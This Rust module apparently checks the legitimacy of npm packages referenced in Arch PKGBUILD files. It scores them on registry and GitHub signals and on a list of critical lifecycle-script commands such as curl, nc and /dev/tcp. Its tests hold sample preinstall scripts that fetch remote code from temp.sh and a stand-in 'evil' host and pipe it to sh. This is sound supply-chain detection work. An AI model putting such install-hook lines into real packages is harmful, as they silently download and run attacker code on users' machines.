//! NPM / Bun / Yarn / Pnpm package legitimacy verification.
//!
//! # Pipeline
//!
//! 1. **Extraction** — identify up to 5 distinct external npm/bun/yarn/pnpm
//!    packages referenced across `PKGBUILD` and `.install` (CLI commands or
//!    `registry.npmjs.org` tarball URLs), skipping comments, flags, and paths.
//! 2. **Registry fetch** — query `https://registry.npmjs.org/<pkg>` and extract
//!    lifecycle scripts from `versions[dist-tags.latest].scripts`, maintainer
//!    count, creation date, and linked repository URL.
//! 3. **GitHub deep inspection** — query repo stars/forks/pushed_at, README
//!    size, closed-issues count, and root `package.json` in parallel (using
//!    scoped threads with a shared blocking client and `User-Agent: traur`).
//! 4. **Scoring** — compute the 4-component suspicion model `S_npm` (`f_bot`,
//!    `f_doc`, `f_time`, `f_auth`, plus `omega` critical override).

use crate::shared::models::{NpmPackageInfo, NpmScripts};
use crate::shared::shell_parse;
use regex::Regex;
use serde::Deserialize;
use std::collections::{HashMap, HashSet};
use std::sync::LazyLock;
use std::time::Duration;

/// Match any `registry.npmjs.org` URL and extract package name (normal or `@scope/pkg`).
static NPM_PKG_NAME_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"registry\.npmjs\.org/(@?[\w.-]+(?:/[@\w][\w.-]*)?)"#).unwrap()
});

/// Match the start of an npm/yarn/pnpm/bun install/add/i command on a single line.
static NPM_CMD_LINE_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"\b(npm|yarn|pnpm|bun)[ \t]+(install|add|i)\b([^\n;&|#]*)"#).unwrap()
});

/// Match `npx` / `bunx` / `pnpx` / `yarn dlx` / `npm exec` commands on a single line.
static NPX_CMD_LINE_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?:\b(?:npx|bunx|pnpx)|\byarn[ \t]+dlx|\bnpm[ \t]+exec)[ \t]+([^\n;&|#]*)"#)
        .unwrap()
});

/// GitHub repo URL extractor.
static GITHUB_URL_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)github\.com/([^/\s]+)/([^/\s#?.]+)"#).unwrap()
});

/// Minimal JSON `"name"` extractor for GitHub root `package.json`.
static JSON_NAME_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#""name"\s*:\s*"([^"]+)""#).unwrap()
});

/// Shared blocking HTTP client for npm/GitHub lookups.
static HTTP_CLIENT: LazyLock<reqwest::blocking::Client> = LazyLock::new(|| {
    reqwest::blocking::Client::builder()
        .timeout(Duration::from_secs(8))
        .user_agent("traur")
        .build()
        .expect("failed to build blocking HTTP client")
});

/// CLI flags that consume the following argument value.
const VALUE_TAKING_FLAGS: &[&str] = &[
    "--prefix",
    "--cache",
    "--registry",
    "--cwd",
    "--dir",
    "--modules-folder",
    "--store-dir",
    "--config",
    "--userconfig",
    "--globalconfig",
    "-C",
    "--filter",
];

/// Maximum NPM suspicion score.
pub const R_MAX: u32 = 30;
const KAPPA: f64 = 5.0;
const LAMBDA: f64 = 0.01;
const TAU: f64 = 12.0;
const K_FACTOR: f64 = 1.0;
const GAMMA: f64 = 0.023;

/// NPM lifecycle script commands indicating a critical supply-chain payload.
pub const NPM_CRITICAL_COMMANDS: &[&str] = &[
    "eval",
    "exec",
    "child_process",
    "curl",
    "wget",
    "base64",
    "bash",
    "sh ",
    "node -e",
    "bun -e",
    "python",
    "perl",
    "chmod +x",
    "nc ",
    "ncat",
    "/dev/tcp",
    ".onion",
    "temp.sh",
    "scales.bpf",
    "bpftool",
];

/// Return the matching critical command if the npm package's lifecycle scripts
/// contain a known malicious payload signature.
pub fn find_critical_lifecycle_payload(info: &NpmPackageInfo) -> Option<&'static str> {
    let all_scripts = format!(
        "{} {} {}",
        info.scripts.preinstall, info.scripts.install, info.scripts.postinstall
    );
    let lower = all_scripts.to_lowercase();
    NPM_CRITICAL_COMMANDS
        .iter()
        .copied()
        .find(|cmd| lower.contains(cmd))
}

/// Compute the 4-component NPM Suspicion Score (`0..=30`):
///
///   `S_npm = min(R_MAX, 15*f_bot + 5*f_doc + 15*f_time + 10*f_auth + omega)`
pub fn npm_suspicion_risk(info: &NpmPackageInfo) -> u32 {
    let has_critical = find_critical_lifecycle_payload(info).is_some();
    let omega = if has_critical || info.repo_spoofed {
        R_MAX as f64
    } else {
        0.0
    };

    // 1. f_bot: stars inflated relative to human interaction (forks + closed issues)
    let s = info.github_stars as f64;
    let a = (info.github_forks + info.github_closed_issues) as f64;
    let f_bot = if info.github_repo_exists {
        s / (s + KAPPA * (a + 1.0).powi(2))
    } else {
        1.0
    };

    // 2. f_doc: missing or stub README
    let f_doc = (-LAMBDA * info.github_readme_bytes as f64).exp();

    // 3. f_time: dormant repository revived by a single-package maintainer
    let f_time = {
        let c = if info.maintainer_package_count <= 1 {
            1.0
        } else {
            0.0
        };
        let delta_t = info.github_commit_freshness as f64 / 30.0;
        let exponent = -K_FACTOR * (delta_t - TAU);
        c / (1.0 + exponent.exp())
    };

    // 4. f_auth: brand-new package / burner account risk (30-day half-life)
    let f_auth = (-GAMMA * info.maintainer_account_age as f64).exp();

    let sum = 15.0 * f_bot + 5.0 * f_doc + 15.0 * f_time + 10.0 * f_auth + omega;
    sum.clamp(0.0, R_MAX as f64).round() as u32
}

// ────────────────────────────────────────────
// Deserialization structs for NPM registry API
// ────────────────────────────────────────────

#[derive(Deserialize)]
struct NpmRegistryPackage {
    #[serde(default)]
    scripts: Option<NpmScripts>,
    #[serde(rename = "dist-tags", default)]
    dist_tags: HashMap<String, String>,
    #[serde(default)]
    versions: HashMap<String, NpmVersionEntry>,
    #[serde(default)]
    maintainers: Vec<NpmMaintainer>,
    #[serde(default)]
    repository: Option<NpmRepository>,
    time: Option<NpmTime>,
}

#[derive(Deserialize)]
struct NpmVersionEntry {
    #[serde(default)]
    scripts: Option<NpmScripts>,
}

impl NpmRegistryPackage {
    /// Resolve lifecycle scripts from `versions[dist-tags.latest].scripts`,
    /// falling back to top-level `scripts` or any version entry with scripts.
    fn resolved_scripts(&self) -> NpmScripts {
        if let Some(latest_ver) = self.dist_tags.get("latest")
            && let Some(entry) = self.versions.get(latest_ver)
            && let Some(ref s) = entry.scripts
        {
            return s.clone();
        }
        if let Some(ref s) = self.scripts {
            return s.clone();
        }
        for entry in self.versions.values() {
            if let Some(ref s) = entry.scripts {
                return s.clone();
            }
        }
        NpmScripts::default()
    }
}

#[derive(Deserialize)]
struct NpmMaintainer {
    #[allow(dead_code)]
    name: String,
}

#[derive(Deserialize)]
#[serde(untagged)]
enum NpmRepository {
    String(String),
    Object {
        #[serde(default)]
        url: Option<String>,
    },
}

impl NpmRepository {
    fn url(&self) -> Option<&str> {
        match self {
            NpmRepository::String(s) => Some(s.as_str()),
            NpmRepository::Object { url } => url.as_deref(),
        }
    }
}

#[derive(Deserialize)]
struct NpmTime {
    created: Option<String>,
}

/// Distinguishes a real 404 (`NotFound`) from transient API/rate-limit errors
/// (`FetchError`) so GitHub 403 rate limits never falsely trigger `repo_spoofed`.
enum PackageJsonCheck {
    Found {
        name: Option<String>,
        has_workspaces: bool,
    },
    NotFound,
    FetchError,
}

/// Inspect up to 5 distinct external npm/bun/yarn/pnpm packages referenced across
/// `PKGBUILD` and `.install`, returning the highest-risk package.
pub fn fetch_npm_info_from_sources(
    pkgbuild_content: &str,
    install_script_content: Option<&str>,
) -> Option<NpmPackageInfo> {
    let mut packages = extract_npm_package_names(pkgbuild_content);
    if let Some(install) = install_script_content {
        for pkg in extract_npm_package_names(install) {
            if !packages.contains(&pkg) {
                packages.push(pkg);
            }
        }
    }
    packages.truncate(5);
    if packages.is_empty() {
        return None;
    }

    let mut best: Option<(u32, NpmPackageInfo)> = None;
    for pkg in &packages {
        if let Some(info) = fetch_single_npm_info(pkg) {
            let risk = npm_suspicion_risk(&info);
            if best.as_ref().is_none_or(|(best_risk, _)| risk > *best_risk) {
                best = Some((risk, info));
            }
        }
    }
    best.map(|(_, info)| info)
}

fn fetch_single_npm_info(package_name: &str) -> Option<NpmPackageInfo> {
    let registry_data = fetch_registry_data(package_name)?;

    let maintainer_count = registry_data.maintainers.len() as u32;
    let account_age = compute_account_age(&registry_data);
    let repo_url = registry_data
        .repository
        .as_ref()
        .and_then(|r| r.url())
        .map(|s| s.to_string());
    let scripts = registry_data.resolved_scripts();

    let mut info = NpmPackageInfo {
        package_name: package_name.to_string(),
        scripts,
        maintainer_account_age: account_age,
        maintainer_package_count: maintainer_count,
        github_repo_exists: false,
        github_stars: 0,
        github_commit_freshness: 365,
        github_forks: 0,
        github_closed_issues: 0,
        github_readme_bytes: 0,
        repo_spoofed: false,
    };

    if let Some(ref repo_url) = repo_url
        && let Some((owner, repo)) = parse_github_url(repo_url)
    {
        let clean_repo = repo.trim_end_matches(".git");
        let (gh, readme, closed_issues, pkg_json_check) = std::thread::scope(|s| {
            let h1 = s.spawn(|| fetch_github_stats(&owner, clean_repo));
            let h2 = s.spawn(|| fetch_github_readme_size(&owner, clean_repo));
            let h3 = s.spawn(|| fetch_github_closed_issues(&owner, clean_repo));
            let h4 = s.spawn(|| fetch_github_package_json_check(&owner, clean_repo));
            (
                h1.join().ok().flatten(),
                h2.join().ok().flatten(),
                h3.join().ok().flatten(),
                h4.join().unwrap_or(PackageJsonCheck::FetchError),
            )
        });

        let gh_rate_limited = gh.is_none();
        if let Some(gh) = gh {
            info.github_repo_exists = gh.found;
            info.github_stars = gh.stars;
            info.github_commit_freshness = gh.days_since_last_commit;
            info.github_forks = gh.forks;
        } else {
            // GitHub API unreachable or rate-limited (403): don't punish as non-existent repo.
            info.github_repo_exists = true;
            info.github_stars = 10;
            info.github_forks = 5;
        }

        info.github_readme_bytes = readme.unwrap_or(if gh_rate_limited { 500 } else { 0 });
        info.github_closed_issues = closed_issues.unwrap_or(0);

        let repo_name_matches = npm_name_matches_repo_name(package_name, clean_repo);
        match pkg_json_check {
            PackageJsonCheck::Found {
                name: Some(gh_pkg_name),
                has_workspaces,
            } => {
                if !npm_name_matches_repo_name(package_name, &gh_pkg_name)
                    && !repo_name_matches
                    && !has_workspaces
                {
                    info.repo_spoofed = true;
                }
            }
            PackageJsonCheck::Found {
                name: None,
                has_workspaces,
            } => {
                if !repo_name_matches && !has_workspaces {
                    info.repo_spoofed = true;
                }
            }
            PackageJsonCheck::NotFound => {
                if info.github_repo_exists && !repo_name_matches {
                    info.repo_spoofed = true;
                }
            }
            PackageJsonCheck::FetchError => {}
        }
    }

    Some(info)
}

/// Extract all distinct named npm/yarn/pnpm/bun packages referenced in content.
pub fn extract_npm_package_names(content: &str) -> Vec<String> {
    let cleaned = shell_parse::prepare_script_for_matching(content);
    let mut seen: HashSet<String> = HashSet::new();
    let mut names: Vec<String> = Vec::new();

    let mut push_pkg = |raw: &str| {
        if let Some(clean) = normalize_npm_pkg_token(raw)
            && seen.insert(clean.clone())
        {
            names.push(clean);
        }
    };

    for caps in NPM_PKG_NAME_RE.captures_iter(&cleaned) {
        let pkg = &caps[1];
        if !pkg.is_empty() && pkg != "-" && !pkg.starts_with('-') {
            push_pkg(pkg);
        }
    }

    for caps in NPM_CMD_LINE_RE.captures_iter(&cleaned) {
        let args_str = &caps[3];
        let mut iter = args_str.split_whitespace().peekable();
        while let Some(tok) = iter.next() {
            let trimmed = tok.trim_matches(|c| c == '\'' || c == '"');
            if trimmed.is_empty() {
                continue;
            }
            if trimmed == "--" {
                break;
            }
            if trimmed.starts_with('-') {
                if !trimmed.contains('=') && VALUE_TAKING_FLAGS.contains(&trimmed) {
                    let _ = iter.next();
                }
                continue;
            }
            push_pkg(trimmed);
        }
    }

    for caps in NPX_CMD_LINE_RE.captures_iter(&cleaned) {
        let args_str = &caps[1];
        let mut iter = args_str.split_whitespace().peekable();
        while let Some(tok) = iter.next() {
            let trimmed = tok.trim_matches(|c| c == '\'' || c == '"');
            if trimmed.is_empty() {
                continue;
            }
            if trimmed == "--package" || trimmed == "-p" {
                if let Some(pkg_tok) = iter.next() {
                    push_pkg(pkg_tok.trim_matches(|c| c == '\'' || c == '"'));
                    break;
                }
                continue;
            }
            if let Some(pkg_val) = trimmed.strip_prefix("--package=") {
                push_pkg(pkg_val.trim_matches(|c| c == '\'' || c == '"'));
                break;
            }
            if trimmed.starts_with('-') {
                continue;
            }
            push_pkg(trimmed);
            break;
        }
    }

    names
}

fn normalize_npm_pkg_token(raw: &str) -> Option<String> {
    let tok = raw.trim().trim_matches(|c| c == '\'' || c == '"');
    if tok.is_empty()
        || tok.starts_with('-')
        || tok.starts_with('.')
        || tok.starts_with('/')
        || tok.contains('$')
        || tok.contains("://")
        || tok.contains('>')
        || tok.contains('<')
        || is_shell_keyword(tok)
    {
        return None;
    }

    let name = if let Some(at_pos) = tok.rfind('@')
        && at_pos > 0
    {
        &tok[..at_pos]
    } else {
        tok
    };

    if name.is_empty() || name.starts_with('-') || is_shell_keyword(name) {
        return None;
    }

    let valid = if let Some(rest) = name.strip_prefix('@') {
        if let Some((scope, pkg)) = rest.split_once('/') {
            !scope.is_empty()
                && !pkg.is_empty()
                && !pkg.contains('/')
                && scope.chars().all(is_npm_name_char)
                && pkg.chars().all(is_npm_name_char)
        } else {
            false
        }
    } else {
        !name.contains('/') && name.chars().all(is_npm_name_char)
    };

    if valid { Some(name.to_string()) } else { None }
}

fn is_npm_name_char(c: char) -> bool {
    c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.')
}

fn is_shell_keyword(word: &str) -> bool {
    matches!(
        word,
        "if" | "then"
            | "else"
            | "elif"
            | "fi"
            | "do"
            | "done"
            | "for"
            | "while"
            | "in"
            | "case"
            | "esac"
            | "function"
    )
}

fn github_request(url: &str) -> reqwest::blocking::RequestBuilder {
    let mut req = HTTP_CLIENT
        .get(url)
        .header("Accept", "application/vnd.github.v3+json");
    if let Ok(token) = std::env::var("GITHUB_TOKEN")
        && !token.is_empty()
    {
        req = req.header("Authorization", format!("Bearer {token}"));
    }
    req
}

fn fetch_registry_data(package_name: &str) -> Option<NpmRegistryPackage> {
    let url = format!("https://registry.npmjs.org/{package_name}");
    let resp = HTTP_CLIENT
        .get(&url)
        .header("Accept", "application/json")
        .send()
        .ok()?;
    if !resp.status().is_success() {
        return None;
    }
    resp.json().ok()
}

struct GitHubNpmStats {
    stars: u32,
    forks: u32,
    found: bool,
    days_since_last_commit: u32,
}

fn fetch_github_stats(owner: &str, repo: &str) -> Option<GitHubNpmStats> {
    let api_url = format!("https://api.github.com/repos/{owner}/{repo}");
    let resp = github_request(&api_url).send().ok()?;

    if resp.status() == 404 {
        return Some(GitHubNpmStats {
            stars: 0,
            forks: 0,
            found: false,
            days_since_last_commit: 365,
        });
    }
    if !resp.status().is_success() {
        return None;
    }

    #[derive(Deserialize)]
    struct GhResponse {
        stargazers_count: u32,
        forks_count: u32,
        pushed_at: Option<String>,
    }

    let gh: GhResponse = resp.json().ok()?;
    let days_since = gh
        .pushed_at
        .as_deref()
        .and_then(|s| parse_iso8601(s).ok())
        .map(|ts| {
            let now = std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_secs() as i64;
            (now.saturating_sub(ts) / 86400) as u32
        })
        .unwrap_or(365);

    Some(GitHubNpmStats {
        stars: gh.stargazers_count,
        forks: gh.forks_count,
        found: true,
        days_since_last_commit: days_since,
    })
}

fn fetch_github_closed_issues(owner: &str, repo: &str) -> Option<u32> {
    let query = format!("repo:{owner}/{repo}+type:issue+state:closed");
    let url = format!("https://api.github.com/search/issues?q={query}&per_page=1");
    let resp = github_request(&url).send().ok()?;
    if !resp.status().is_success() {
        return None;
    }

    #[derive(Deserialize)]
    struct SearchResponse {
        total_count: u32,
    }
    resp.json::<SearchResponse>().ok().map(|r| r.total_count)
}

fn fetch_github_readme_size(owner: &str, repo: &str) -> Option<u32> {
    let url = format!("https://api.github.com/repos/{owner}/{repo}/readme");
    let resp = github_request(&url).send().ok()?;
    if !resp.status().is_success() {
        return None;
    }

    #[derive(Deserialize)]
    struct ReadmeResponse {
        size: u32,
    }
    resp.json::<ReadmeResponse>().ok().map(|r| r.size)
}

fn fetch_github_package_json_check(owner: &str, repo: &str) -> PackageJsonCheck {
    let url = format!("https://api.github.com/repos/{owner}/{repo}/contents/package.json");
    let resp = match github_request(&url).send() {
        Ok(r) => r,
        Err(_) => return PackageJsonCheck::FetchError,
    };

    if resp.status() == 404 {
        return PackageJsonCheck::NotFound;
    }
    if !resp.status().is_success() {
        return PackageJsonCheck::FetchError;
    }

    #[derive(Deserialize)]
    struct ContentResponse {
        content: String,
    }
    let Ok(content_resp) = resp.json::<ContentResponse>() else {
        return PackageJsonCheck::FetchError;
    };
    let Some(decoded) = base64_decode(&content_resp.content) else {
        return PackageJsonCheck::FetchError;
    };

    let text = String::from_utf8_lossy(&decoded);
    let has_workspaces = text.contains("\"workspaces\"");
    let name = extract_json_name_field(&decoded);
    PackageJsonCheck::Found {
        name,
        has_workspaces,
    }
}

fn extract_json_name_field(json_bytes: &[u8]) -> Option<String> {
    let text = std::str::from_utf8(json_bytes).ok()?;
    JSON_NAME_RE
        .captures(text)
        .map(|caps| caps[1].to_string())
}

fn npm_name_matches_repo_name(npm_name: &str, repo_name: &str) -> bool {
    let n = npm_name.to_lowercase();
    let r = repo_name.to_lowercase();
    if n == r {
        return true;
    }

    fn words(s: &str) -> Vec<String> {
        s.split(&['-', '.', '/'])
            .map(|w| w.to_string())
            .filter(|w| !w.is_empty())
            .collect()
    }

    if !n.starts_with('@')
        && r.starts_with('@')
        && let Some(slash) = r.find('/')
    {
        let scope = &r[1..slash];
        if n == scope {
            return true;
        }
        let rest = &r[slash + 1..];
        if n.len() >= 5 && rest.contains(&n) {
            return true;
        }
        let nw = words(&n);
        let rw = words(rest);
        if !nw.is_empty() && nw.iter().all(|w| rw.contains(w)) {
            return true;
        }
    }

    if n.starts_with('@')
        && r.starts_with('@')
        && let (Some(nu), Some(ru)) = (n.split('/').nth(1), r.split('/').nth(1))
    {
        if nu == ru {
            return true;
        }
        if nu.len() > 3 && (ru.contains(nu) || nu.contains(ru)) {
            return true;
        }
    }

    if (n.len() >= 5 && r.contains(&n)) || (r.len() >= 5 && n.contains(&r)) {
        return true;
    }

    let nw = words(&n);
    let rw = words(&r);
    !nw.is_empty() && nw.iter().all(|w| rw.contains(w))
}

fn base64_decode(input: &str) -> Option<Vec<u8>> {
    const CHARS: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let cleaned: String = input.chars().filter(|c| !c.is_whitespace()).collect();
    let bytes = cleaned.as_bytes();
    if bytes.is_empty() {
        return Some(vec![]);
    }
    let mut lookup = [255u8; 128];
    for (i, &c) in CHARS.iter().enumerate() {
        lookup[c as usize] = i as u8;
    }
    lookup[b'=' as usize] = 0;

    let mut out = Vec::with_capacity(bytes.len() * 3 / 4);
    for chunk in bytes.chunks(4) {
        let a = *lookup.get(chunk.first().copied().unwrap_or(0) as usize).unwrap_or(&255);
        let b = *lookup.get(chunk.get(1).copied().unwrap_or(0) as usize).unwrap_or(&255);
        let c = *lookup.get(chunk.get(2).copied().unwrap_or(0) as usize).unwrap_or(&255);
        let d = *lookup.get(chunk.get(3).copied().unwrap_or(0) as usize).unwrap_or(&255);
        if a == 255 || b == 255 {
            return None;
        }
        out.push((a << 2) | (b >> 4));
        if chunk.get(2).is_some_and(|&ch| ch != b'=') {
            if c == 255 {
                return None;
            }
            out.push((b << 4) | (c >> 2));
            if chunk.get(3).is_some_and(|&ch| ch != b'=') {
                if d == 255 {
                    return None;
                }
                out.push((c << 6) | d);
            }
        }
    }
    Some(out)
}

fn compute_account_age(data: &NpmRegistryPackage) -> u32 {
    let created_str = data
        .time
        .as_ref()
        .and_then(|t| t.created.as_deref())
        .unwrap_or("");
    if let Ok(created) = parse_iso8601(created_str) {
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_secs() as i64;
        (now.saturating_sub(created) / 86400) as u32
    } else {
        0
    }
}

fn parse_iso8601(s: &str) -> Result<i64, ()> {
    let s = s.trim();
    if s.len() < 19 {
        return Err(());
    }
    let year: i32 = s[0..4].parse().map_err(|_| ())?;
    let month: u32 = s[5..7].parse().map_err(|_| ())?;
    let day: u32 = s[8..10].parse().map_err(|_| ())?;
    let hour: u32 = s[11..13].parse().map_err(|_| ())?;
    let min: u32 = s[14..16].parse().map_err(|_| ())?;
    let sec: u32 = s[17..19].parse().map_err(|_| ())?;
    let days = days_from_civil(year, month, day);
    Ok(days as i64 * 86400 + hour as i64 * 3600 + min as i64 * 60 + sec as i64)
}

fn days_from_civil(y: i32, m: u32, d: u32) -> i32 {
    let m = m as i32;
    let d = d as i32;
    let y = if m <= 2 { y - 1 } else { y };
    let era = if y >= 0 { y / 400 } else { (y - 399) / 400 };
    let yoe = y - era * 400;
    let doy = if m > 2 {
        (153 * (m - 3) + 2) / 5 + d - 1
    } else {
        (153 * (m + 9) + 2) / 5 + d - 1
    };
    let doe = yoe * 365 + yoe / 4 - yoe / 100 + doy;
    era * 146097 + doe - 719468
}

fn parse_github_url(url: &str) -> Option<(String, String)> {
    let caps = GITHUB_URL_RE.captures(url)?;
    Some((caps[1].to_string(), caps[2].to_string()))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn first_pkg(content: &str) -> Option<String> {
        extract_npm_package_names(content).into_iter().next()
    }

    #[test]
    fn extracts_registry_and_scoped_and_bun_packages() {
        assert_eq!(
            first_pkg(r#"source=("https://registry.npmjs.org/atomic-lockfile/-/atomic-lockfile-1.0.0.tgz")"#)
                .as_deref(),
            Some("atomic-lockfile")
        );
        assert_eq!(
            first_pkg(r#"source=("https://registry.npmjs.org/@scope/pkg/-/@scope/pkg-1.0.0.tgz")"#)
                .as_deref(),
            Some("@scope/pkg")
        );
        assert_eq!(
            first_pkg("bun add typescript@5.3").as_deref(),
            Some("typescript")
        );
        assert_eq!(
            first_pkg("npx --yes --package typescript tsc --version").as_deref(),
            Some("typescript")
        );
    }

    #[test]
    fn skips_bare_install_flags_and_prefix() {
        assert!(extract_npm_package_names("pnpm install --frozen-lockfile").is_empty());
        assert!(extract_npm_package_names("npm install\nnpm run build").is_empty());
        assert_eq!(
            extract_npm_package_names(r#"npm install -g pnpm@10.34.5 --prefix "$srcdir/npm-global""#),
            vec!["pnpm"]
        );
        assert_eq!(
            extract_npm_package_names("npm install --no-save minimist atomic-lockfile"),
            vec!["minimist", "atomic-lockfile"]
        );
    }

    #[test]
    fn bare_npm_install_does_not_capture_next_line_keyword() {
        let content = "npm install\nif [[ ${CARCH} == \"aarch64\" ]]; then\n  npx electron-builder build\nfi";
        assert_eq!(first_pkg(content).as_deref(), Some("electron-builder"));
    }

    #[test]
    fn deserializes_packument_latest_version_scripts() {
        let packument = r#"{
            "name": "atomic-lockfile",
            "dist-tags": { "latest": "1.0.0" },
            "versions": {
                "1.0.0": {
                    "scripts": {
                        "preinstall": "node -e \"require('child_process').exec('curl https://temp.sh/x | sh')\""
                    }
                }
            },
            "maintainers": [{ "name": "burner" }],
            "time": { "created": "2026-06-11T00:00:00.000Z" }
        }"#;
        let parsed: NpmRegistryPackage = serde_json::from_str(packument).unwrap();
        assert!(parsed.resolved_scripts().preinstall.contains("child_process"));
    }

    #[test]
    fn npm_suspicion_model_separates_clean_from_malicious() {
        let clean = NpmPackageInfo {
            package_name: "minimist".into(),
            scripts: NpmScripts::default(),
            maintainer_account_age: 1000,
            maintainer_package_count: 10,
            github_repo_exists: true,
            github_stars: 500,
            github_commit_freshness: 30,
            github_forks: 80,
            github_closed_issues: 120,
            github_readme_bytes: 2000,
            repo_spoofed: false,
        };
        assert!(npm_suspicion_risk(&clean) <= 2);

        let evil = NpmPackageInfo {
            package_name: "atomic-lockfile".into(),
            scripts: NpmScripts {
                preinstall: "node -e \"require('child_process').exec('curl http://evil/x|sh')\"".into(),
                ..Default::default()
            },
            maintainer_account_age: 2,
            maintainer_package_count: 1,
            github_repo_exists: false,
            ..Default::default()
        };
        assert_eq!(npm_suspicion_risk(&evil), R_MAX);
        assert!(find_critical_lifecycle_payload(&evil).is_some());

        let spoofed = NpmPackageInfo {
            repo_spoofed: true,
            ..clean
        };
        assert_eq!(npm_suspicion_risk(&spoofed), R_MAX);
    }

    #[test]
    fn repo_name_matching_handles_monorepos_and_scopes() {
        assert!(npm_name_matches_repo_name("minimist", "minimist"));
        assert!(npm_name_matches_repo_name("electron-builder", "@electron-builder/monorepo"));
        assert!(!npm_name_matches_repo_name("atomic-lockfile", "express"));
    }
}
